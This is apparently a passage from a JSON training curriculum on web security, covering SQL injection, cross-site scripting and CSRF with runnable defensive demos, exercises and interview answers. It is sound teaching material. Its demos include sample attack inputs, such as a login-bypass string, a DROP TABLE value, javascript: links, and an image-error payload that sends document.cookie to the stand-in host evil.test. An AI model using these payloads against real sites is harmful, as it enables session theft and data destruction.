    "whyItExists": "Teams repeat the same classes of mistakes, so a shared ranked list gives engineers, auditors and customers a common starting point. It focuses limited review time on categories that cause the most real incidents.",
    "whenToUse": "As a design and code review checklist, a base for security acceptance criteria, training material, and the common language when a customer's security team sends a questionnaire.",
    "whenNotToUse": "It is not a compliance standard or a complete test plan. Do not treat \"we covered the Top 10\" as proof of security; it ignores business logic flaws specific to your product.",
    "commonMistakes": [
      "Treating the list as a one-time pre-launch checkbox instead of a standing part of review and CI.",
      "Memorizing names and ranks but never mapping each category to concrete code, tests and alerts in your own system.",
      "Relying on a scanner alone; business-logic access control bugs need hand-written two-user tests.",
      "Fixing injection with blacklists or quote escaping instead of parameterized queries.",
      "Ignoring dependencies until an audit finds a known CVE."
    ],
    "exercises": [
      {
        "difficulty": "Easy",
        "prompt": "Pick five categories from the current OWASP list and for each write one sentence describing a real way it could occur in an API you know, plus one control that stops it."
      },
      {
        "difficulty": "Medium",
        "prompt": "Reproduce the sqlite injection demo, then add a login-style query with two parameters and prove with tests that a hostile username and a hostile password both return no rows."
      },
      {
        "difficulty": "Medium",
        "prompt": "Mini-project: write a review checklist for a small file-upload and download service, mapping at least six OWASP categories to concrete code review questions and one automated test each."
      },
      {
        "difficulty": "Hard",
        "prompt": "On a service you own, break it on purpose: concatenated SQL, a traversal in a download route, a missing ownership check, a verbose error that prints a stack trace. Write the test that catches each, then fix them."
      },
      {
        "difficulty": "Hard",
        "prompt": "Write a one-page security baseline for a customer deployment: the categories, the control and owner for each, the CI scans that run, what is logged and alerted, and how you answer their security questionnaire."
      }
    ],
    "interviewQuestions": [
      {
        "question": "What is the OWASP Top 10, and what is it not?",
        "answer": "It is a regularly updated awareness list of the most critical web application risk categories. It is not a complete standard or a guarantee; use it as a checklist and shared vocabulary, and use ASVS plus threat modeling for deeper work."
      },
      {
        "question": "Name three categories and a control for each.",
        "answer": "Broken access control: centralized authorization with object-level checks and two-user tests. Injection: parameterized queries and output encoding. Vulnerable components: pinned dependencies, automated scanning and a patch process."
      },
      {
        "question": "Why does parameterization fix SQL injection when escaping does not reliably?",
        "answer": "Parameters send query structure and values separately, so a value can never change the structure. Escaping depends on getting every context and encoding right, and a single miss reopens the hole."
      },
      {
        "question": "A customer's security team sends a questionnaire mapping to the Top 10. How do you respond?",
        "answer": "Answer per category with the actual control, the evidence (tests, scan reports, config) and honest gaps with a remediation date. Do not claim coverage you cannot show. A short, accurate document builds more trust than confident vague answers."
      },
      {
        "question": "You join a project with no security process. Where do you start?",
        "answer": "Start with highest-yield items: a central authorization check with two-user tests, parameterized queries, secrets out of the repo, dependency scanning in CI and basic logging of auth failures. Then do a light threat model for the riskiest feature and schedule the rest."
      },
      {
        "question": "Is a clean automated scan enough to ship?",
        "answer": "No. Scanners find known patterns and old CVEs but not business logic flaws such as one tenant reading another's data. Combine scans with targeted tests of your access rules, a design review of risky flows, and monitoring after release."
      }
    ],
    "relatedTopics": [
      "authentication-vs-authorization",
      "api-authentication",
      "least-privilege-permissions",
      "cross-site-scripting",
      "csrf"
    ],
    "keywords": [
      "OWASP",
      "injection",
      "broken access control",
      "SSRF",
      "ASVS",
      "path traversal",
      "threat model"
    ]
  },
  {
    "id": "sql-injection",
    "title": "SQL injection",
    "level": "beginner",
    "description": "Phase 7 (Security engineering): untrusted input changes the meaning of a database query; fix it with parameters, allow-lists and least privilege.",
    "explanation": "**SQL injection** happens when user-controlled text is glued into a SQL string, so the database parses it as part of the command instead of as data. Input such as `' OR '1'='1` turns `WHERE email = '...'` into a condition that is always true.\n\nThe root cause is **mixing code and data in one channel**. The fix is to separate them: a **parameterized query** (prepared statement) sends the SQL text first, with placeholders (`?`, `$1`, `:name`), and the values separately. The database has already parsed the statement, so a value can never become syntax. This is why escaping by hand and blocklists of bad words are weak: you are trying to guess every way a string can break out, instead of removing the channel.\n\nKnow the limits of parameters. They bind **values** only. Table names, column names, `ORDER BY` columns and sort directions cannot be placeholders, so you map the request to a fixed **allow-list** in code. ORMs and query builders parameterize in normal use, but their raw-SQL escape hatches (`raw()`, `$queryRawUnsafe`, string-interpolated fragments) bring the risk back.\n\n**Second-order injection**: input is stored safely, then later read back and concatenated into a different query by other code. Treat data from your own database as untrusted too. **Blind injection**: the page shows nothing, but the attacker infers data from true/false behaviour or response timing, so hiding error messages is not a defence.\n\n**What actually goes wrong in production**\n- *One raw query slips in*: a team uses an ORM everywhere, then one report endpoint builds SQL with a template string. Search the codebase for string-built SQL, ban it in review, and add a lint rule or static-analysis check (for example Semgrep or CodeQL rules) in CI.\n- *Dynamic sort or filter column*: `ORDER BY ${req.query.sort}` cannot be parameterized. Map the request value to a fixed dictionary and reject anything else.\n- *Over-privileged account*: the app connects as the database owner, so one injection can drop tables. Use separate accounts for the app, migrations and reporting, each with minimum grants.",
    "analogy": "A bank form with a blank line where the customer writes the payee. If the clerk reads whatever is written there as instructions, a customer who writes \"Ana, and also empty the vault\" gets both. A parameter is a boxed field the clerk only ever reads as a name.",
    "examples": [
      {
        "title": "Unsafe versus parameterized query (runnable, in-memory SQLite)",
        "language": "python",
        "code": "import sqlite3\n\ndb = sqlite3.connect(\":memory:\")\ndb.execute(\"CREATE TABLE users (email TEXT, role TEXT)\")\ndb.executemany(\"INSERT INTO users VALUES (?, ?)\", [(\"ana@x.io\", \"admin\"), (\"bo@x.io\", \"user\")])\n\ndef find_unsafe(email):\n    sql = \"SELECT email, role FROM users WHERE email = '\" + email + \"'\"\n    return db.execute(sql).fetchall()\n\ndef find_safe(email):\n    return db.execute(\"SELECT email, role FROM users WHERE email = ?\", (email,)).fetchall()\n\nattack = \"' OR '1'='1\"\nprint(\"unsafe:\", find_unsafe(attack))\nprint(\"safe  :\", find_safe(attack))\nprint(\"normal:\", find_safe(\"bo@x.io\"))",
        "explanation": "Runs offline with the standard library. The concatenated query returns every user, including the admin, for one crafted string. The parameterized query treats the whole string as an email that does not exist.",
        "walkthrough": [
          {
            "code": "db = sqlite3.connect(\":memory:\")",
            "explanation": "A throwaway in-memory database, so the demo touches nothing real."
          },
          {
            "code": "attack = \"' OR '1'='1\"",
            "explanation": "The first quote closes the string, then OR '1'='1' makes the condition true for every row."
          },
          {
            "code": "db.execute(\"... WHERE email = ?\", (email,))",
            "explanation": "The placeholder keeps the SQL fixed. The value is sent separately and is only ever compared as text."
          },
          {
            "code": "print(\"safe  :\", find_safe(attack))",
            "explanation": "Prints an empty list: no user has that literal email. A normal email still works, so behaviour for honest input is unchanged."
          }
        ]
      },
      {
        "title": "Dynamic ORDER BY with an allow-list (failure case, runnable)",
        "language": "python",
        "code": "import sqlite3\n\ndb = sqlite3.connect(\":memory:\")\ndb.execute(\"CREATE TABLE orders (id INTEGER, total REAL, created TEXT)\")\ndb.executemany(\"INSERT INTO orders VALUES (?, ?, ?)\", [(1, 30, \"2024-01-02\"), (2, 10, \"2024-01-01\")])\n\nSORTABLE = {\"total\": \"total\", \"created\": \"created\", \"id\": \"id\"}\n\ndef list_orders(sort_key, direction):\n    column = SORTABLE.get(sort_key)\n    if column is None:\n        raise ValueError(\"sort must be one of \" + \", \".join(sorted(SORTABLE)))\n    order = \"DESC\" if direction == \"desc\" else \"ASC\"\n    return db.execute(\"SELECT id FROM orders ORDER BY \" + column + \" \" + order).fetchall()\n\nprint(list_orders(\"total\", \"asc\"))\nprint(list_orders(\"created\", \"desc\"))\ntry:\n    list_orders(\"total; DROP TABLE orders\", \"asc\")\nexcept ValueError as error:\n    print(\"rejected:\", error)\nprint(db.execute(\"SELECT COUNT(*) FROM orders\").fetchone())",
        "explanation": "Identifiers cannot be bound as parameters, so the request value is looked up in a fixed dictionary. A hostile value is rejected before any SQL is built, and the table is still intact afterwards."
      }
    ],
    "howItWorks": "1. The app sends the statement text with placeholders. The database parses and plans it, so the structure (tables, columns, operators) is now fixed.\n2. The app sends the values separately (the driver uses a bind step or safely quotes them for you).\n3. The database substitutes values into the already-parsed plan as data. No value can add a clause.\n4. For identifiers and keywords, your code chooses from a fixed list and builds that fragment itself.",
    "whyItExists": "Early web code built queries as strings because it was the obvious thing to do, and SQL has no built-in separation between commands and values. Injection has been on the OWASP lists for years because one forgotten concatenation is enough.",
    "whenToUse": "Use parameters for every statement that includes any outside value, always: request fields, headers, file contents, and values read back from your own database.",
    "whenNotToUse": "There is no case for string-built SQL with outside input. Do not rely on input validation or escaping alone as the primary defence.",
    "commonMistakes": [
      "Parameterizing values but interpolating the sort column or table name from the request without an allow-list.",
      "Escaping quotes by hand or blocklisting words like DROP; attackers use other forms, encodings and database-specific syntax.",
      "Trusting an ORM completely and then using its raw or unsafe query method with string formatting.",
      "Assuming data read from your own database is safe to concatenate into another query (second-order injection).",
      "Connecting with an admin or owner account, so a single injection can read other schemas or drop tables."
    ],
    "exercises": [
      {
        "difficulty": "Easy",
        "prompt": "Take five query snippets (some concatenated, some parameterized, one with a dynamic ORDER BY) and classify each as safe or unsafe. For each unsafe one, say exactly which character sequence breaks out of the string and what the fix is."
      },
      {
        "difficulty": "Medium",
        "prompt": "Using the SQLite demo, build a search function with a name filter and a sort option. Parameterize the filter, allow-list the sort, and add tests for normal input, a quote in the name (O'Brien), and a hostile sort value."
      },
      {
        "difficulty": "Medium",
        "prompt": "Mini-project: a customer-facing order lookup API (any language, SQLite or Postgres). Add pagination, filtering and sorting with no string-built SQL, and use a database role that can only SELECT from the tables it needs."
      },
      {
        "difficulty": "Hard",
        "prompt": "Break it on purpose in a local sandbox: write a deliberately vulnerable endpoint, then demonstrate a login bypass, a data dump with UNION, a boolean-blind inference, and a second-order case (store a hostile name, use it later). Fix each and keep the tests."
      },
      {
        "difficulty": "Hard",
        "prompt": "Write a one-page secure-query standard: the parameters-only rule, the allow-list pattern, raw-SQL review, the database account model and the CI check for string-built SQL."
      }
    ],
    "interviewQuestions": [
      {
        "question": "What is SQL injection and what is the correct fix?",
        "answer": "It is untrusted input being parsed as SQL because it was concatenated into the query text. The fix is parameterized queries or prepared statements, which send the structure and the values separately. Escaping and blocklists are fragile and should not be the primary defence."
      },
      {
        "question": "Why can you not use a parameter for a table or column name?",
        "answer": "Placeholders bind values into an already-parsed statement, but identifiers decide what the statement is, so they must be known at parse time. Map the request to a fixed allow-list in code and build only that fragment yourself. Reject anything not in the list."
      },
      {
        "question": "Does using an ORM make you immune?",
        "answer": "No. Normal ORM calls parameterize, but raw query helpers, string-interpolated fragments in where clauses and dynamic order-by arguments can reintroduce injection. Review every raw-SQL escape hatch and prefer the ORM's bound-parameter form."
      },
      {
        "question": "A page shows no errors and no data. Can it still be injectable?",
        "answer": "Yes. In blind injection the attacker asks yes/no questions and reads the answer from page differences or response time. Hiding errors helps a little, but only parameterization removes the flaw."
      },
      {
        "question": "A customer's legacy report tool builds SQL from form fields and you cannot rewrite it this quarter. What do you do?",
        "answer": "Reduce blast radius first: run it under a read-only account limited to the needed views, put it behind authentication and network restrictions, and validate inputs strictly by type and length. Log and alert on odd queries. Then agree a dated plan to replace the concatenation with parameters, and record the accepted risk in writing."
      },
      {
        "question": "What is second-order SQL injection and how do you find it?",
        "answer": "Input is stored safely but later retrieved and concatenated into another query elsewhere. You find it by tracing data flow from every storage read to every query, not just from request to query. The fix is the same: parameterize everything, even values that came from your own database."
      }
    ],
    "relatedTopics": [
      "owasp-top-10",
      "least-privilege-permissions",
      "secure-api-design",
      "threat-modeling"
    ],
    "keywords": [
      "SQL injection",
      "parameterized queries",
      "prepared statements",
      "allow-list",
      "ORM raw query",
      "blind injection",
      "least privilege"
    ]
  },
  {
    "id": "cross-site-scripting",
    "title": "Cross-site scripting",
    "level": "intermediate",
    "description": "Phase 7 (Security engineering): attacker-supplied script runs in another user's browser; fix it with context-aware output encoding, safe URLs and CSP.",
    "explanation": "**Cross-site scripting (XSS)** is when a page includes attacker-controlled text in a way the browser runs as code. Script then executes with the victim's session on your site: it can read page data, call your API as the user, change what the page shows, or capture what they type.\n\nThree kinds, named by where the untrusted text travels:\n- **Stored**: saved (a comment, a profile name) and shown to other users later.\n- **Reflected**: carried in the request (a search term in the URL) and echoed in the response.\n- **DOM-based**: front-end code reads something like `location.hash` and writes it into the page with `innerHTML`, never touching the server.\n\nThe core rule is **encode on output, for the context**. The same text needs different encoding in each place: HTML body and quoted attributes need HTML entity encoding (`<` becomes `&lt;`), JavaScript strings need JavaScript escaping, URLs need URL-encoding, and CSS needs its own. HTML-encoding does **not** make a URL safe: `href=\"javascript:...\"` runs script with no angle brackets at all, so link targets need a scheme allow-list (`https:`, `http:`, `mailto:`).\n\nPrefer APIs that cannot be misused: `textContent` instead of `innerHTML`, and frameworks that escape by default (React escapes text, but `dangerouslySetInnerHTML`, `href` from user data and server-rendered raw templates are the usual holes). When you must allow user HTML (rich text), run it through a maintained sanitizer such as **DOMPurify** with an allow-list; never write your own regex sanitizer.\n\n**What actually goes wrong in production**\n- *Rich-text feature added late*: a customer wants bold and links in notes, someone turns on raw HTML. Sanitize with DOMPurify on input and again on output, and keep an allow-list of tags.\n- *Link from user data*: a profile website field is encoded but rendered as `href`, so `javascript:` executes on click. Validate the scheme with the URL parser.\n- *Third-party script*: a vendor tag or widget is compromised and runs with full page access. Limit third-party scripts, use CSP and Subresource Integrity (SRI) where the vendor allows it.",
    "analogy": "A printer that prints whatever it receives. If a visitor hands in a page that says \"now also print: all customer names\", and the printer obeys, that is XSS. Encoding is making the printer treat the visitor's page as a picture to reproduce, never as instructions.",
    "examples": [
      {
        "title": "Unsafe versus encoded output (runnable, prints the HTML)",
        "language": "javascript",
        "code": "const escapeHtml = (text) =>\n  String(text).replace(/[&<>\"']/g, (ch) => ({ \"&\": \"&amp;\", \"<\": \"&lt;\", \">\": \"&gt;\", '\"': \"&quot;\", \"'\": \"&#39;\" })[ch]);\n\nconst comment = '<img src=x onerror=\"fetch(\\'//evil.test/?c=\\'+document.cookie)\">';\n\nconst unsafe = \"<p>\" + comment + \"</p>\";\nconst safe = \"<p>\" + escapeHtml(comment) + \"</p>\";\n\nconsole.log(\"unsafe:\", unsafe);\nconsole.log(\"safe  :\", safe);\n\nconst nameInAttribute = 'x\" onmouseover=\"alert(1)';\nconsole.log(\"attr unsafe:\", '<input value=\"' + nameInAttribute + '\">');\nconsole.log(\"attr safe  :\", '<input value=\"' + escapeHtml(nameInAttribute) + '\">');",
        "explanation": "Run it with node. The unsafe string contains a live event handler that would run in a browser. The encoded version shows the same characters as visible text. The attribute case shows why quotes must be encoded too.",
        "walkthrough": [
          {
            "code": "const escapeHtml = (text) => String(text).replace(/[&<>\"']/g, ...)",
            "explanation": "Replaces the five characters that can start a tag, end an attribute or begin an entity with their HTML entities."
          },
          {
            "code": "const unsafe = \"<p>\" + comment + \"</p>\";",
            "explanation": "Concatenating raw input into markup means the browser would parse it as an element."
          },
          {
            "code": "const safe = \"<p>\" + escapeHtml(comment) + \"</p>\";",
            "explanation": "Now it renders as literal text on the page."
          },
          {
            "code": "'<input value=\"' + escapeHtml(nameInAttribute) + '\">'",
            "explanation": "Inside a quoted attribute, encoding the double quote is what stops the value from ending early and adding an onmouseover handler."
          }
        ]
      },
      {
        "title": "Safe link rendering: scheme allow-list (failure case, runnable)",
        "language": "javascript",
        "code": "const escapeHtml = (text) =>\n  String(text).replace(/[&<>\"']/g, (ch) => ({ \"&\": \"&amp;\", \"<\": \"&lt;\", \">\": \"&gt;\", '\"': \"&quot;\", \"'\": \"&#39;\" })[ch]);\n\nfunction safeHref(input) {\n  let url;\n  try {\n    url = new URL(input);\n  } catch {\n    return null;\n  }\n  return [\"https:\", \"http:\", \"mailto:\"].includes(url.protocol) ? url.href : null;\n}\n\nfunction renderLink(label, input) {\n  const href = safeHref(input);\n  if (href === null) return escapeHtml(label);\n  return '<a href=\"' + escapeHtml(href) + '\" rel=\"noopener noreferrer\">' + escapeHtml(label) + \"</a>\";\n}\n\nconsole.log(renderLink(\"docs\", \"https://example.com/a?x=1&y=2\"));\nconsole.log(renderLink(\"click me\", \"javascript:alert(document.cookie)\"));\nconsole.log(renderLink(\"sneaky\", \"  JaVaScRiPt:alert(1)\"));\nconsole.log(renderLink(\"data\", \"data:text/html,<script>alert(1)</script>\"));\nconsole.log(renderLink(\"broken\", \"not a url\"));",
        "explanation": "HTML-encoding alone would leave javascript: links working. The URL parser normalizes case and whitespace, and only allow-listed schemes become links. Anything else is shown as plain encoded text."
      }
    ],
    "howItWorks": "1. Untrusted text enters (form field, URL, API, file, third-party feed).\n2. Your code places it in an output context: HTML body, attribute, JavaScript, URL or CSS.\n3. If the text is not encoded for that exact context, the browser's parser may switch from reading data to reading code.\n4. The defence is to encode at the point of output, per context, and to use APIs (`textContent`, `setAttribute`, framework bindings) that keep data as data.",
    "whyItExists": "Browsers mix content and code in one document, and sites have always echoed user text into pages. Any place where data is turned into markup without care becomes a script injection point.",
    "whenToUse": "Apply output encoding everywhere user or third-party text is rendered, use framework escaping by default, sanitize with DOMPurify wherever HTML must be allowed, and ship a CSP on every app.",
    "whenNotToUse": "Do not strip or block characters on input as your main defence; it breaks legitimate text (O'Brien, math, code) and still misses contexts. Do not use CSP as the only control, and do not write your own HTML sanitizer.",
    "commonMistakes": [
      "Using `innerHTML` or `dangerouslySetInnerHTML` with user data because it was convenient for formatting.",
      "HTML-encoding a value but placing it in an `href`, `src` or inline event handler where a `javascript:` URL or JS context needs different handling.",
      "Sanitizing with a hand-written regex that removes `<script>` but misses `<img onerror>`, SVG and encoded forms.",
      "Encoding on input and storing the encoded form, then double-encoding or leaving other outputs (CSV, JSON in a script tag) unprotected.",
      "Adding a CSP with `unsafe-inline` and `*` sources, which blocks almost nothing."
    ],
    "exercises": [
      {
        "difficulty": "Easy",
        "prompt": "For each of these, name the XSS type and the right encoding context: a search page that echoes ?q=, a comments list, a script that writes location.hash into the page, and a profile website link."
      },
      {
        "difficulty": "Medium",
        "prompt": "Extend the escapeHtml demo: add a function that safely embeds a JSON object inside a script tag (hint: escape < and the line separator characters), and test it with a value containing </script>."
      },
      {
        "difficulty": "Medium",
        "prompt": "Mini-project: a small notes page that supports bold and links. Sanitize the allowed HTML with DOMPurify (or a documented allow-list), render links through a scheme check, and add a CSP header with a nonce."
      },
      {
        "difficulty": "Hard",
        "prompt": "In a local sandbox, make a deliberately vulnerable page with stored, reflected and DOM XSS. Fix each and keep the tests."
      },
      {
        "difficulty": "Hard",
        "prompt": "Write a one-page frontend security checklist: banned APIs, escaping per context, sanitizer config, the CSP template, third-party script approval and CI tests."
      }
    ],
    "interviewQuestions": [
      {
        "question": "What is the difference between stored, reflected and DOM XSS?",
        "answer": "Stored XSS is saved on the server and served to other users. Reflected comes from the current request and is echoed back. DOM XSS happens entirely in front-end code that writes untrusted data into the page. The fix is the same idea, safe output, but the place to fix differs: server template, or client code."
      },
      {
        "question": "Why is HTML escaping not enough for a link href?",
        "answer": "A value like javascript:alert(1) contains no characters that HTML escaping changes, yet the browser runs it when clicked. Parse the URL and allow only known schemes such as https, http and mailto, and show anything else as text."
      },
      {
        "question": "Does an HttpOnly cookie protect against XSS?",
        "answer": "It stops script from reading that cookie, so it limits session theft. But the injected script can still call your APIs as the user, change the page and capture input, so it does not prevent XSS or its main impact."
      },
      {
        "question": "How does a CSP help and where does it fall short?",
        "answer": "A strict CSP lets the browser refuse inline scripts and unknown script sources, turning many injection bugs into blocked requests. It falls short if it is loose (unsafe-inline, wildcard hosts), if an allowed host serves attacker content, and it does not stop non-script damage such as injected forms. Treat it as defence in depth."
      },
      {
        "question": "A customer needs users to paste formatted text. What do you do?",
        "answer": "Use a maintained sanitizer like DOMPurify with a minimal tag and attribute allow-list, sanitize at render time as well as on input, force safe link attributes, and ship a strict CSP. Prefer a structured format such as Markdown rendered by a safe library if the formatting needs are small."
      },
      {
        "question": "A security scan reports XSS in a vendor's widget you embed. How do you respond?",
        "answer": "Confirm it reproduces, check whether the widget runs on a page with sensitive actions, and report it to the vendor. Meanwhile reduce exposure: isolate it in a sandboxed iframe or a separate origin, tighten CSP, or remove it from authenticated pages until fixed."
      }
    ],
    "relatedTopics": [
      "owasp-top-10",
      "csrf",
      "cors",
      "secure-api-design"
    ],
    "keywords": [
      "XSS",
      "output encoding",
      "DOMPurify",
      "Content Security Policy",
      "innerHTML",
      "javascript: URL",
      "HttpOnly"
    ]
  },
  {
    "id": "csrf",
    "title": "CSRF",
    "level": "intermediate",
    "description": "Phase 7 (Security engineering): a malicious site makes the victim's browser send an authenticated request; stop it with SameSite cookies, tokens and Origin checks.",
    "explanation": "**Cross-site request forgery (CSRF)** abuses the fact that browsers attach cookies to requests automatically, whichever site triggered the request. If you are logged in to a bank and visit a hostile page, that page can make your browser submit a form to the bank, and the cookie rides along. The server sees a valid session and has no built-in way to know the user did not intend it. The attacker cannot read the response; the harm is the **state-changing action** (transfer money, change email, add an admin).\n\nIt applies when authentication is **ambient**: cookies, and also HTTP basic auth or client certificates, which the browser sends on its own. An API that requires an `Authorization: Bearer` header set by your own JavaScript is not exposed this way, because a foreign page cannot set it.\n\nLayered defences, commonly used together:\n- **SameSite cookies**: `Lax` (the common browser default now, but explicit is better) withholds the cookie on cross-site POSTs and subresource requests; `Strict` also withholds it on top-level navigations from other sites.\n- **CSRF token**: a secret value tied to the session, sent in a hidden field or custom header, that the server verifies. A foreign site cannot read it because of the same-origin policy.\n- **Origin / Referer check**: the server rejects state-changing requests whose `Origin` is not on an allow-list.\n- **Safe methods**: never change state on GET, since GET links and images are the easiest cross-site triggers.\n\n**What actually goes wrong in production**\n- *Cross-site embedding needed*: your widget lives in a customer's page and needs cookies, so someone sets `SameSite=None` and drops CSRF checks. Keep tokens on, add Origin allow-listing, or move the widget to token-based auth.\n- *Token validation skipped on some routes*: a new endpoint is added outside the middleware, or the check only runs `if token present`. Enforce globally, deny by default, and test missing and wrong tokens.\n- *Proxy strips Origin or Referer*: the check blocks real users or gets disabled. Test through the real proxy, and fall back to the token as the primary control.",
    "analogy": "A forged signature on a cheque is checked by the bank only by looking at the signature. CSRF is a stranger putting the cheque in your hand while you stand at the counter. A CSRF token is the bank also asking for a secret code printed on a card only you carry.",
    "examples": [
      {
        "title": "Cookie-only versus token-protected endpoint (runnable simulation)",
        "language": "javascript",
        "code": "const { createHmac, timingSafeEqual } = require(\"node:crypto\");\n\nconst SECRET = \"server-side-secret\";\nconst sessions = { \"sess-alice\": { user: \"alice\", balance: 100 } };\n\nconst tokenFor = (sessionId) => createHmac(\"sha256\", SECRET).update(sessionId).digest(\"hex\");\n\nfunction transfer(request, requireToken) {\n  const session = sessions[request.cookies.session];\n  if (!session) return \"401 not logged in\";\n  if (requireToken) {\n    const expected = Buffer.from(tokenFor(request.cookies.session));\n    const given = Buffer.from(String(request.body.csrf ?? \"\"));\n    if (given.length !== expected.length || !timingSafeEqual(given, expected)) return \"403 bad csrf token\";\n  }\n  session.balance -= request.body.amount;\n  return \"200 balance \" + session.balance;\n}\n\nconst forged = { cookies: { session: \"sess-alice\" }, body: { amount: 50 } };\nconsole.log(\"no defence    :\", transfer(forged, false));\nconsole.log(\"forged + token:\", transfer(forged, true));\nconst legit = { cookies: { session: \"sess-alice\" }, body: { amount: 10, csrf: tokenFor(\"sess-alice\") } };\nconsole.log(\"legit + token :\", transfer(legit, true));",
        "explanation": "A tiny in-process model of a server. The forged request carries the victim's session cookie (the browser added it) but cannot know the token, so it is rejected, while the legitimate form that embedded the token succeeds.",
        "walkthrough": [
          {
            "code": "const sessions = { \"sess-alice\": { user: \"alice\", balance: 100 } };",
            "explanation": "Server state: one logged-in session with a balance."
          },
          {
            "code": "timingSafeEqual(given, expected)",
            "explanation": "Constant-time comparison avoids leaking the token through timing. Lengths are checked first because the function requires equal lengths."
          },
          {
            "code": "transfer(forged, false)",
            "explanation": "Without a token check, the forged request is indistinguishable from a real one: the balance drops."
          },
          {
            "code": "transfer(forged, true) / transfer(legit, true)",
            "explanation": "With the check, the forged one returns 403 and the legitimate request, which includes the token from the page, returns 200."
          }
        ]
      },
      {
        "title": "Origin allow-list including look-alike and null origins (runnable)",
        "language": "javascript",
        "code": "const ALLOWED = new Set([\"https://app.example.com\"]);\n\nfunction originAllowed(headers) {\n  const origin = headers[\"origin\"];\n  if (origin !== undefined) return ALLOWED.has(origin);\n  const referer = headers[\"referer\"];\n  if (referer !== undefined) {\n    try {\n      return ALLOWED.has(new URL(referer).origin);\n    } catch {\n      return false;\n    }\n  }\n  return false;\n}\n\nconst cases = [\n  [\"same site\", { origin: \"https://app.example.com\" }],\n  [\"other site\", { origin: \"https://evil.test\" }],\n  [\"lookalike prefix\", { origin: \"https://app.example.com.evil.test\" }],\n  [\"sandboxed iframe\", { origin: \"null\" }],\n  [\"referer only, ok\", { referer: \"https://app.example.com/settings\" }],\n  [\"no headers\", {}],\n];\nfor (const [name, headers] of cases) {\n  console.log(name.padEnd(18), originAllowed(headers) ? \"ALLOW\" : \"BLOCK\");\n}",
        "explanation": "Exact-match comparison is the point: a prefix or substring check would let app.example.com.evil.test through. Sandboxed iframes send the string null, and missing headers are denied for state-changing requests."
      }
    ],
    "howItWorks": "1. Alice logs in; the server sets a session cookie and embeds a CSRF token in pages (or issues it via a cookie or endpoint).\n2. Her browser later visits evil.test, which auto-submits a form to your site.\n3. The browser attaches the cookie unless SameSite blocks it. The token is not attached, because evil.test cannot read it.\n4. The server rejects the request: wrong or missing token, or an Origin outside the allow-list.\n5. Legitimate pages include the token in the form or request header, so they pass.",
    "whyItExists": "Cookies were designed to identify a browser, not a user's intent, and the web lets any page send requests to any site. CSRF protections add the missing proof that the request came from your own pages.",
    "whenToUse": "Use CSRF protection on any cookie-authenticated site or API that changes state, including login, settings and payment endpoints.",
    "whenNotToUse": "You do not need CSRF tokens for APIs authenticated only by a header your client code sets (bearer tokens in memory), or for requests with no ambient credentials. Do not treat SameSite as a complete fix, and do not use CORS as a CSRF defence: CORS governs reading responses, and simple form posts are sent regardless.",
    "commonMistakes": [
      "Relying on a POST-only rule: forms can POST cross-site; the method does not protect you.",
      "Changing state on GET (for example /delete?id=3), which images and links can trigger even with SameSite=Lax.",
      "Checking Origin with `startsWith` or `includes`, which accepts attacker-controlled look-alike hosts.",
      "Validating the token only when it is present, so omitting it bypasses the check.",
      "Setting `SameSite=None` for convenience without keeping token or Origin checks."
    ],
    "exercises": [
      {
        "difficulty": "Easy",
        "prompt": "Draw the sequence of a CSRF attack on a cookie-authenticated transfer endpoint, then mark the three points where a defence (SameSite, token, Origin) would stop it. Explain why a bearer-header API is not affected."
      },
      {
        "difficulty": "Medium",
        "prompt": "Implement a double-submit cookie scheme in Node with a signed token, plus middleware that rejects POST, PUT, PATCH and DELETE without a valid matching header. Test missing, wrong and valid tokens."
      },
      {
        "difficulty": "Medium",
        "prompt": "Mini-project: a small notes app with login using cookies. Add a settings form that changes the email, protect it with a per-session token and SameSite=Lax, and write a second local HTML page that tries to forge the request."
      },
      {
        "difficulty": "Hard",
        "prompt": "Break it on purpose: try the forged form with cookies set to SameSite=None, SameSite=Lax and Strict; test with a sibling subdomain page; test a GET state change; remove the Origin header via a proxy. Fix each and keep the tests."
      },
      {
        "difficulty": "Hard",
        "prompt": "Write a one-page CSRF decision record: which defence layers you chose and why, the exception list (webhooks, widgets) and the regression tests per rule."
      }
    ],
    "interviewQuestions": [
      {
        "question": "Explain CSRF and what makes it possible.",
        "answer": "A hostile site causes the victim's browser to send a request to a site where they are logged in. Because browsers attach cookies automatically, the server sees a valid session."
      },
      {
        "question": "Is SameSite=Lax enough?",
        "answer": "It blocks cross-site POSTs and subresource requests, which covers the classic attacks, but not same-site attackers such as a compromised subdomain, not top-level GET navigations that change state, and behaviour differs for older browsers. Keep tokens or Origin checks for sensitive actions."
      },
      {
        "question": "Why does CORS not protect against CSRF?",
        "answer": "CORS controls whether a page can read a cross-origin response. Simple requests such as form posts are sent regardless, and the damage is the server-side effect, which already happened."
      },
      {
        "question": "Do bearer-token APIs need CSRF protection?",
        "answer": "Generally not, since the Authorization header is set by your client code and a foreign page cannot add it. The exception is when the token is also stored in a cookie that is sent automatically; then you are back to ambient authentication."
      },
      {
        "question": "How do XSS and CSRF relate?",
        "answer": "XSS lets attacker script run on your origin, so it can read CSRF tokens and call your API directly, defeating CSRF defences. CSRF needs no code execution on your site but only works when credentials are ambient."
      },
      {
        "question": "A customer embeds your app in an iframe on their domain and logins break. What do you do?",
        "answer": "Third-party cookie restrictions block your cookie in that context. Do not just set SameSite=None and remove checks."
      }
    ],
    "relatedTopics": [
      "cors",
      "cross-site-scripting",
      "authentication-vs-authorization",
      "secure-api-design",
      "owasp-top-10"
    ],
    "keywords": [
      "CSRF",
      "SameSite cookies",
      "CSRF token",
      "double-submit cookie",
      "Origin header",
      "ambient authority"
    ]
  },
  {
    "id": "ssrf",
    "title": "SSRF",
    "level": "advanced",
    "description": "Phase 7 (Security engineering): an attacker makes your server fetch a URL, often one that reaches internal systems; defend with allow-lists, resolved-IP checks and network isolation.",
